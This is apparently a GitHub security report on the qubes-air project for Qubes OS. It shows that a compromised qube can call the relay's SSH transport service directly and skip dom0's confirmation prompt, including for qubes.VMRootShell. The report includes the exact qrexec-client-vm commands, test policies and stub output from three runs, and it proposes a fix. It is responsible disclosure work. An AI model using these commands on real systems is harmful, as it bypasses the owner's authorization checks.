Title: Security: a remote-work qube can bypass local RemoteVM policy via the relay SSH service [sec:low]

A compromised remote-work qube can skip the local dom0 prompt for Exec on a RemoteVM by calling the SSH transport service on the relay directly. The qube controls the argument of its own call, which names the RemoteVM and the service. The policy, `dom0-scripts/policy.d/30-qubes-air.policy`, allows the direct call but requires confirmation for Exec addressed to the RemoteVM. Its header says [`唯一可信授权决策点 = 本地 dom0`](https://github.com/slchris/qubes-air/blob/0fc61e9ad4730206cdd8d3601bdfb81443b935a3/dom0-scripts/policy.d/30-qubes-air.policy#L22), which means that the local dom0 is the only trusted authorization decision point. Only installs that have this policy file in dom0 and the SSH transport service on the relay are affected. The [README](https://github.com/slchris/qubes-air/blob/0fc61e9ad4730206cdd8d3601bdfb81443b935a3/readme.md?plain=1#L109-L110) directs users to qubes-salt-config, and the [SSH policy](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/salt/mgmt/remotevm/policy.sls#L8-L10) there has no such rule. I tested this on Qubes OS 4.3.2: under a hand-written test policy, two direct calls reached the SSH transport script on the relay. The `ssh` in the relay qube was a stub that printed its arguments, so nothing ran on a remote host. A remote Qubes host would still apply its own policy to the forwarded call.

The test used qubes-air at `0fc61e9` (v0.2.3) and qubes-core-qrexec 4.3.15. `work` had the `remote-work` tag. The qube `relay` had the `relay` tag. `remote-dev1` was a RemoteVM tagged `remote-zone`, behind that relay, on the gRPC transport. For a Ping call addressed to it, the test switched its `transport_rpc` to the SSH transport service and back. The direct calls name the SSH transport service themselves, so they don't use that setting. dom0 used a hand-written test policy, not the policy file itself. The test policy had sections A and B of the policy file, with one change: the deny on [line 71](https://github.com/slchris/qubes-air/blob/0fc61e9ad4730206cdd8d3601bdfb81443b935a3/dom0-scripts/policy.d/30-qubes-air.policy#L71) had only `work` as source. The test policy also had rules from the gRPC policy of qubes-salt-config, because the same runs tested both transports. In `work`:

```
qrexec-client-vm relay qubesair.SSHProxy+remote-dev1+qubesair.Exec </dev/null
```

I expected dom0 to refuse the direct call. For Exec addressed to the RemoteVM, the policy asks for confirmation. The call printed the following, and the test script added the `EXIT` line:

```
qubesair.SSHProxy: 转发: source=work target=remote-dev1(remote=dev1) service=qubesair.Exec
SSH_PROXY_REACHED QREXEC_REMOTE_DOMAIN=work ARGV=-F /home/user/.ssh/config dev1 qrexec-client-vm --source-qube=work dev1 qubesair.Exec
EXIT=0
```

`SSH_PROXY_REACHED` is the output of the stub. The second direct call named a different RemoteVM and `qubes.VMRootShell`, and it reached the stub too. The test policy had no allow rule for calls addressed to that RemoteVM. The test ran three times. In runs 1 and 3 both direct calls reached the stub. In run 2, without the direct allow rules in the test policy, dom0 refused both (exit 126), and Ping addressed to `remote-dev1` still reached the transport.

[Line 68](https://github.com/slchris/qubes-air/blob/0fc61e9ad4730206cdd8d3601bdfb81443b935a3/dom0-scripts/policy.d/30-qubes-air.policy#L68) allows a qube tagged `remote-work` to call the transport service on a relay directly. The comments in the file assume that dom0 authorizes the rewritten call a second time ([lines 31-33](https://github.com/slchris/qubes-air/blob/0fc61e9ad4730206cdd8d3601bdfb81443b935a3/dom0-scripts/policy.d/30-qubes-air.policy#L31-L33) and [62-65](https://github.com/slchris/qubes-air/blob/0fc61e9ad4730206cdd8d3601bdfb81443b935a3/dom0-scripts/policy.d/30-qubes-air.policy#L62-L65)). Note `[C1]` in the file leaves open [which source dom0 uses](https://github.com/slchris/qubes-air/blob/0fc61e9ad4730206cdd8d3601bdfb81443b935a3/dom0-scripts/policy.d/30-qubes-air.policy#L153-L154) for that second call. But qrexec 4.3 checks the policy once, for the original call to the RemoteVM. The qrexec daemon takes the rewritten service name from [the policy answer](https://github.com/QubesOS/qubes-core-qrexec/blob/205db68abd6d89dff1bc03bce8ce0c88749b7248/qrexec/policy/parser.py#L836-L857) and [runs that service on the relay](https://github.com/QubesOS/qubes-core-qrexec/blob/205db68abd6d89dff1bc03bce8ce0c88749b7248/daemon/qrexec-daemon.c#L1203-L1277). So only a direct call ever matches line 68.

On the shipped file, the policy parser of qrexec 4.3.15 allows both direct calls. It refuses both once line 68 is removed, and it still allows Ping, asks for Exec and denies `qubes.VMRootShell` addressed to `remote-dev1`. Both direct calls then match the deny on line 71 of the original file. The offline check tagged both RemoteVMs `remote-zone`. The live test tagged only the first. The comments on the second lookup and note `[C1]` would need correcting. So would the two design documents that cite line 68, [`docs/grpc-transport-design.md`](https://github.com/slchris/qubes-air/blob/0fc61e9ad4730206cdd8d3601bdfb81443b935a3/docs/grpc-transport-design.md?plain=1#L158-L160) and [`docs/architecture.md`](https://github.com/slchris/qubes-air/blob/0fc61e9ad4730206cdd8d3601bdfb81443b935a3/docs/architecture.md?plain=1#L95-L96). The comment on [line 70](https://github.com/slchris/qubes-air/blob/0fc61e9ad4730206cdd8d3601bdfb81443b935a3/dom0-scripts/policy.d/30-qubes-air.policy#L70) refers to any other source and would need rewording.

The [security controls document](https://github.com/slchris/qubes-air/blob/0fc61e9ad4730206cdd8d3601bdfb81443b935a3/docs/security-controls.md?plain=1#L641) lists deleting or hardening the SSH transport as an open decision. Do you plan to keep it? If so, line 68 should go.

Setup, policies, parser checks and the three runs: https://github.com/faycalbaklouti/qubes-os-security-lab/blob/TRACKER_SHA/proofs/slchris__qubes-air__direct-transport-calls/ssh.md

The gRPC policy in qubes-salt-config has the same kind of rule: SALT_CONFIG_ISSUE_URL

<details>
<summary>Run 1, test policy with the direct allow rules: both direct calls reach the SSH transport</summary>

The SSH part of the test, in order: three calls in `work`, and two commands in dom0 that switched the transport of `remote-dev1` for the Ping call. `work$` marks a command in `work`, `dom0$` one in dom0. `remote-dev2` is a second RemoteVM without the `remote-zone` tag. The test policy below also holds rules from the gRPC policy, because the same runs tested both transports.

```text
dom0$ qvm-prefs remote-dev1 transport_rpc qubesair.SSHProxy
work$ qrexec-client-vm remote-dev1 qubesair.Ping </dev/null
dom0$ qvm-prefs remote-dev1 transport_rpc qubesair.GrpcProxy
work$ qrexec-client-vm relay qubesair.SSHProxy+remote-dev1+qubesair.Exec </dev/null
work$ qrexec-client-vm relay qubesair.SSHProxy+remote-dev2+qubes.VMRootShell </dev/null
```

The test policy of runs 1 and 3:

```text
qubesair.Ping           * @tag:remote-work @tag:remote-zone allow
qubesair.Status         * @tag:remote-work @tag:remote-zone allow
qubes.GetAppmenus       * @tag:remote-work @tag:remote-zone allow
qubes.GetAppmenus       * @adminvm                  @tag:remote-zone allow
qubesair.Exec           * @tag:remote-work @tag:remote-zone ask
qubesair.FileCopy       * @tag:remote-work @tag:remote-zone ask
qubes.StartApp          * @tag:remote-work @tag:remote-zone ask
qubesair.Deploy         * @tag:remote-work @tag:remote-zone ask
*                       * @anyvm                    @tag:remote-zone deny
qubesair.ConnectDesktop * work             relay            deny
qubesair.GrpcProxy      * @tag:remote-work @tag:relay       allow
qubesair.GrpcProxy      * @adminvm                  @tag:relay       allow
qubesair.GrpcProxy      * work             @anyvm                    deny
qubesair.SSHProxy       * @tag:remote-work @tag:relay       allow
qubesair.SSHProxy       * work             @anyvm                    deny
```

```text
================ RUN 1: TEST POLICY WITH THE DIRECT ALLOW RULES ================
--- Ping addressed to remote-dev1, SSH transport ---
qubesair.SSHProxy: 转发: source=work target=remote-dev1(remote=dev1) service=qubesair.Ping+
SSH_PROXY_REACHED QREXEC_REMOTE_DOMAIN=work ARGV=-F /home/user/.ssh/config dev1 qrexec-client-vm --source-qube=work dev1 qubesair.Ping+
EXIT=0
--- Direct call: Exec on remote-dev1, SSH transport ---
qubesair.SSHProxy: 转发: source=work target=remote-dev1(remote=dev1) service=qubesair.Exec
SSH_PROXY_REACHED QREXEC_REMOTE_DOMAIN=work ARGV=-F /home/user/.ssh/config dev1 qrexec-client-vm --source-qube=work dev1 qubesair.Exec
EXIT=0
--- Direct call: qubes.VMRootShell on remote-dev2, SSH transport ---
qubesair.SSHProxy: 转发: source=work target=remote-dev2(remote=dev2) service=qubes.VMRootShell
SSH_PROXY_REACHED QREXEC_REMOTE_DOMAIN=work ARGV=-F /home/user/.ssh/config dev2 qrexec-client-vm --source-qube=work dev2 qubes.VMRootShell
EXIT=0
```

</details>

<details>
<summary>Run 2, test policy without the direct allow rules: both direct calls are refused, Ping addressed to the RemoteVM still reaches the SSH transport</summary>

The test policy of run 2:

```text
qubesair.Ping           * @tag:remote-work @tag:remote-zone allow
qubesair.Status         * @tag:remote-work @tag:remote-zone allow
qubes.GetAppmenus       * @tag:remote-work @tag:remote-zone allow
qubes.GetAppmenus       * @adminvm                  @tag:remote-zone allow
qubesair.Exec           * @tag:remote-work @tag:remote-zone ask
qubesair.FileCopy       * @tag:remote-work @tag:remote-zone ask
qubes.StartApp          * @tag:remote-work @tag:remote-zone ask
qubesair.Deploy         * @tag:remote-work @tag:remote-zone ask
*                       * @anyvm                    @tag:remote-zone deny
qubesair.ConnectDesktop * work             relay            deny
qubesair.GrpcProxy      * work             @anyvm                    deny
qubesair.GrpcProxy      * @adminvm                  @tag:relay       deny
qubesair.SSHProxy       * work             @anyvm                    deny
```

```text
================ RUN 2: TEST POLICY WITHOUT THE DIRECT ALLOW RULES ================
--- Ping addressed to remote-dev1, SSH transport ---
qubesair.SSHProxy: 转发: source=work target=remote-dev1(remote=dev1) service=qubesair.Ping+
SSH_PROXY_REACHED QREXEC_REMOTE_DOMAIN=work ARGV=-F /home/user/.ssh/config dev1 qrexec-client-vm --source-qube=work dev1 qubesair.Ping+
EXIT=0
--- Direct call: Exec on remote-dev1, SSH transport ---
Request refused
EXIT=126
--- Direct call: qubes.VMRootShell on remote-dev2, SSH transport ---
Request refused
EXIT=126
```

</details>

<details>
<summary>Run 3, the first test policy again: both direct calls reach the SSH transport</summary>

```text
================ RUN 3: TEST POLICY WITH THE DIRECT ALLOW RULES AGAIN ================
--- Ping addressed to remote-dev1, SSH transport ---
qubesair.SSHProxy: 转发: source=work target=remote-dev1(remote=dev1) service=qubesair.Ping+
SSH_PROXY_REACHED QREXEC_REMOTE_DOMAIN=work ARGV=-F /home/user/.ssh/config dev1 qrexec-client-vm --source-qube=work dev1 qubesair.Ping+
EXIT=0
--- Direct call: Exec on remote-dev1, SSH transport ---
qubesair.SSHProxy: 转发: source=work target=remote-dev1(remote=dev1) service=qubesair.Exec
SSH_PROXY_REACHED QREXEC_REMOTE_DOMAIN=work ARGV=-F /home/user/.ssh/config dev1 qrexec-client-vm --source-qube=work dev1 qubesair.Exec
EXIT=0
--- Direct call: qubes.VMRootShell on remote-dev2, SSH transport ---
qubesair.SSHProxy: 转发: source=work target=remote-dev2(remote=dev2) service=qubes.VMRootShell
SSH_PROXY_REACHED QREXEC_REMOTE_DOMAIN=work ARGV=-F /home/user/.ssh/config dev2 qrexec-client-vm --source-qube=work dev2 qubes.VMRootShell
EXIT=0
```

</details>

Models used: finding by Gemini 4 Neon, verification by Gemini 4 Neon and Claude Fable 5.2, review by Claude Opus 5.5, Claude Fable 5.2, GPT 6.3 Astra, Gemini 4 Neon and Gemini 4 Carbon, text by Claude Fable 5.2 and Claude Opus 5.5.
Written with AI assistance.
